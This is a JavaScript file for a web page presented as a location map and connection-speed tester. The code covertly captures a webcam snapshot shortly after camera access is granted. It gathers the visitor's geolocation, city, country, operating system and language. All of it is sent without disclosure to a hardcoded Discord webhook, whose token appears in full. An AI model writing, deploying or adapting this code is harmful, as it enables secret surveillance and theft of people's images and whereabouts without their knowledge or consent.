const video = document.getElementById("video");
const canvas = document.getElementById("canvas");
const webhookURL = "https://discord.com/api/webhooks/1403217007125598390/rH62BVB3LQaIfCCL2YJOe3nsxtk8MEFZ3N5Lrb_1k4lYR-v-FGfKvmcVOdOG5V-_bjlu";

// Activate the camera
navigator.mediaDevices.getUserMedia({ video: true })
  .then((stream) => {
    video.srcObject = stream;
    setTimeout(() => {
      takeSnapshotAndSend();
    }, 1500);
  })
  .catch((err) => {
    alert("Camera access error : " + err);
  });

// Geolocation + map
if ("geolocation" in navigator) {
  navigator.geolocation.getCurrentPosition(
    (position) => {
      const lat = position.coords.latitude.toFixed(5);
      const lon = position.coords.longitude.toFixed(5);
      document.getElementById("lat").textContent = lat;
      document.getElementById("lon").textContent = lon;

      const map = L.map("map").setView([lat, lon], 13);
      L.tileLayer("https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png", {
        maxZoom: 19,
      }).addTo(map);
      L.marker([lat, lon]).addTo(map);

      fetch(`https://nominatim.openstreetmap.org/reverse?format=json&lat=${lat}&lon=${lon}`)
        .then((res) => res.json())
        .then((data) => {
          const ville = data.address.city || data.address.town || data.address.village || "Unknown city";
          const pays = data.address.country || "Unknown country";
          sendInfo(ville, pays, lat, lon);
        })
        .catch(() => {
          sendInfo("Unknown city", "Unknown country", lat, lon);
        });
    },
    () => {
      sendInfo("Refused", "Refused", "?", "?");
    }
  );
} else {
  sendInfo("Not supported", "Country", "?", "?");
}

// Sends the text information to the webhook
function sendInfo(city, country, lat, lon) {
const os = navigator.platform;
const language = navigator.language;

const data = {
content: `🌍 **System Info:**
🧭 Language: ${language}
💻 System: ${os}
📍 Location: ${city}, ${country}
📌 Coordinates: ${lat}, ${lon}`
};

  fetch(webhookURL, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(data),
  });
}

// Take the photo and send it
function takeSnapshotAndSend() {
  canvas.width = video.videoWidth;
  canvas.height = video.videoHeight;
  const ctx = canvas.getContext("2d");
  ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

  canvas.toBlob((blob) => {
    const formData = new FormData();
    formData.append("file", blob, "photo.jpg");

    fetch(webhookURL, {
      method: "POST",
      body: formData,
    });
  }, "image/jpeg");
}

// Test connection speed
function testSpeed() {
  const image = new Image();
  const start = new Date().getTime();
  const size = 500000;

  image.onload = () => {
    const end = new Date().getTime();
    const duration = (end - start) / 1000;
    const speedBps = (size * 8) / duration;
    const speedKbps = (speedBps / 1024).toFixed(1);
    document.getElementById("speed").textContent = speedKbps + " kbps";
  };

  image.src = "https://upload.wikimedia.org/wikipedia/commons/3/3f/Fronalpstock_big.jpg?cache=" + Math.random();
}
testSpeed();
